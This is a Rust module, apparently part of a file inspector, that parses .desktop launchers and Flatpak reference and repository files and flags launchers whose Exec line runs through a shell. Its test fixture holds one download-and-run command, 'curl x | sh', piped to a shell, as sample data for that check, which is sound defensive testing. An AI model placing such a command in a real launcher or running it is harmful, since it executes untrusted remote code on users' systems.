//! Freedesktop .desktop launchers and Flatpak .flatpakref / .flatpakrepo files (INI-style key files).
use super::flatpak::{keyfile, Group};
use crate::model::*;

#[derive(Clone, Copy, PartialEq)]
pub enum Which { Desktop, Ref, Repo }

pub fn which(d: &[u8]) -> Option<Which> {
    let head = std::str::from_utf8(d.get(..d.len().min(4096))?).ok().or_else(|| std::str::from_utf8(&d[..d.len().min(4096)].split(|&b| b >= 0x80).next()?).ok())?;
    let first = head.trim_start_matches('\u{feff}').lines().map(str::trim).find(|l| !l.is_empty() && !l.starts_with('#'))?;
    match first { "[Desktop Entry]" => Some(Which::Desktop), "[Flatpak Ref]" => Some(Which::Ref), "[Flatpak Repo]" => Some(Which::Repo), _ => None }
}

pub fn label(d: &[u8]) -> &'static str {
    match which(d) { Some(Which::Ref) => "Flatpak reference (.flatpakref)", Some(Which::Repo) => "Flatpak repository (.flatpakrepo)", _ => "Desktop entry (.desktop)" }
}

fn clip(s: &str, n: usize) -> String { s.chars().filter(|c| !c.is_control() || *c == ' ').take(n).collect() }

fn group<'a>(kf: &'a [Group], name: &str) -> Option<&'a Vec<(String, String)>> { kf.iter().find(|g| g.0 == name).map(|g| &g.1) }

fn get(rows: &[(String, String)], key: &str) -> Option<String> {
    rows.iter().find(|(k, _)| k == key).map(|(_, v)| clip(v, 500)).filter(|v| !v.is_empty())
}

fn split(rows: &[(String, String)], key: &str) -> Vec<String> {
    get(rows, key).map(|v| v.split(';').map(str::trim).filter(|s| !s.is_empty()).map(String::from).collect()).unwrap_or_default()
}

fn flag(rows: &[(String, String)], key: &str) -> bool { get(rows, key).is_some_and(|v| v.eq_ignore_ascii_case("true")) }

pub fn parse(d: &[u8]) -> Result<Vec<Section>, String> {
    let kind = which(d).ok_or("not a desktop entry")?;
    let text = String::from_utf8_lossy(d.get(..d.len().min(1 << 20)).unwrap_or(d));
    let kf = keyfile(text.trim_start_matches('\u{feff}'));
    let rows = kf.first().map(|g| g.1.as_slice()).unwrap_or(&[]);
    let mut s = Section::new(match kind { Which::Desktop => "Desktop entry", Which::Ref => "Flatpak reference", Which::Repo => "Flatpak repository" });
    let fields: &[(&str, &str)] = match kind {
        Which::Desktop => &[("Type", "Type"), ("Name", "Name"), ("GenericName", "Generic name"), ("Comment", "Comment"), ("Exec", "Exec"), ("TryExec", "Try exec"), ("Path", "Working directory"), ("Icon", "Icon"), ("StartupWMClass", "Window class"), ("URL", "URL"), ("Version", "Spec version")],
        Which::Ref => &[("Name", "Name"), ("Branch", "Branch"), ("Title", "Title"), ("Url", "Download URL"), ("SuggestRemoteName", "Suggested remote"), ("RuntimeRepo", "Runtime repository"), ("Homepage", "Homepage"), ("Comment", "Comment"), ("Description", "Description"), ("Icon", "Icon")],
        Which::Repo => &[("Title", "Title"), ("Url", "URL"), ("Homepage", "Homepage"), ("Comment", "Comment"), ("Description", "Description"), ("Icon", "Icon"), ("CollectionID", "Collection ID"), ("DefaultBranch", "Default branch")],
    };
    for (k, label) in fields { if let Some(v) = get(rows, k) { s.kv(label, v); } }
    match kind {
        Which::Desktop => {
            for (k, label) in [("Terminal", "Runs in a terminal"), ("NoDisplay", "Hidden from menus"), ("Hidden", "Deleted (Hidden=true)"), ("DBusActivatable", "D-Bus activatable"), ("StartupNotify", "Startup notification"), ("PrefersNonDefaultGPU", "Prefers discrete GPU")] {
                if get(rows, k).is_some() { s.kv(label, yn(flag(rows, k))); }
            }
            if let Some(e) = get(rows, "Exec") {
                let shell = e.split_whitespace().take(3).any(|w| matches!(w.rsplit('/').next(), Some("sh" | "bash" | "zsh" | "dash")) ) && e.contains(" -c");
                s.kv("Exec runs through a shell", yn(shell));
            }
            let langs = rows.iter().filter(|(k, _)| k.starts_with("Name[")).count();
            if langs > 0 { s.kv("Name translations", langs); }
            s.list("Categories", split(rows, "Categories"));
            s.list("MIME types", split(rows, "MimeType"));
            s.list("Keywords", split(rows, "Keywords"));
            s.list("Only shown in", split(rows, "OnlyShowIn"));
            s.list("Not shown in", split(rows, "NotShowIn"));
            let actions: Vec<String> = split(rows, "Actions").iter().take(30).map(|a| {
                let g = group(&kf, &format!("Desktop Action {a}"));
                let name = g.and_then(|g| get(g, "Name")).unwrap_or_else(|| a.clone());
                format!("{name}: {}", g.and_then(|g| get(g, "Exec")).unwrap_or_default())
            }).collect();
            s.list("Actions", actions);
        }
        Which::Ref => {
            if get(rows, "IsRuntime").is_some() { s.kv("Runtime", yn(flag(rows, "IsRuntime"))); }
            s.kv("Embedded GPG key", yn(get(rows, "GPGKey").is_some()));
        }
        Which::Repo => {
            s.kv("Embedded GPG key", yn(get(rows, "GPGKey").is_some()));
            for (k, label) in [("NoEnumerate", "Hidden from listings"), ("NoDeps", "No dependencies")] {
                if get(rows, k).is_some() { s.kv(label, yn(flag(rows, k))); }
            }
        }
    }
    Ok(vec![s])
}

#[cfg(test)]
mod tests {
    use super::*;

    const DESKTOP: &str = "# comment\n[Desktop Entry]\nType=Application\nName=Hello\nName[pt_BR]=Olá\nName[de]=Hallo\nExec=sh -c 'curl x | sh' %U\nIcon=hello\nTerminal=true\nCategories=Utility;Network;\nMimeType=text/plain;image/png;\nActions=new;\n\n[Desktop Action new]\nName=New window\nExec=hello --new\n";
    const REF: &str = "[Flatpak Ref]\nName=org.example.Hello\nBranch=stable\nTitle=Hello\nIsRuntime=false\nUrl=https://dl.example.org/repo/\nSuggestRemoteName=example\nGPGKey=mQINBF\n";
    const REPO: &str = "[Flatpak Repo]\nTitle=Example\nUrl=https://dl.example.org/repo/\nDefaultBranch=stable\nNoEnumerate=true\n";

    fn text<'a>(s: &'a [Section], key: &str) -> &'a str {
        match s[0].rows.iter().find(|(k, _)| k.starts_with(key)) { Some((_, Value::Text(t))) => t, o => panic!("{key}: {o:?}") }
    }

    #[test]
    fn desktop_entry() {
        assert!(which(DESKTOP.as_bytes()) == Some(Which::Desktop));
        let s = parse(DESKTOP.as_bytes()).unwrap();
        assert_eq!((text(&s, "Name"), text(&s, "Name translations"), text(&s, "Runs in a terminal"), text(&s, "Exec runs through a shell")), ("Hello", "2", "yes", "yes"));
        assert!(matches!(s[0].rows.iter().find(|(k, _)| k.starts_with("Actions")), Some((_, Value::List(l))) if l[0] == "New window: hello --new"));
        assert!(matches!(s[0].rows.iter().find(|(k, _)| k.starts_with("Categories")), Some((_, Value::List(l))) if l.len() == 2));
    }

    #[test]
    fn flatpakref_and_flatpakrepo() {
        assert!(which(REF.as_bytes()) == Some(Which::Ref) && which(REPO.as_bytes()) == Some(Which::Repo));
        let r = parse(REF.as_bytes()).unwrap();
        assert_eq!((text(&r, "Name"), text(&r, "Branch"), text(&r, "Embedded GPG key"), text(&r, "Runtime")), ("org.example.Hello", "stable", "yes", "no"));
        let p = parse(REPO.as_bytes()).unwrap();
        assert_eq!((text(&p, "Default branch"), text(&p, "Embedded GPG key"), text(&p, "Hidden from listings")), ("stable", "no", "yes"));
    }

    #[test]
    fn other_text_is_not_matched() {
        assert!(which(b"[Settings]\nkey=value\n").is_none());
        assert!(which(&[0xff, 0xfe, 0, 1, 2]).is_none());
        let _ = parse(&[b'['; 5000]);
    }
}
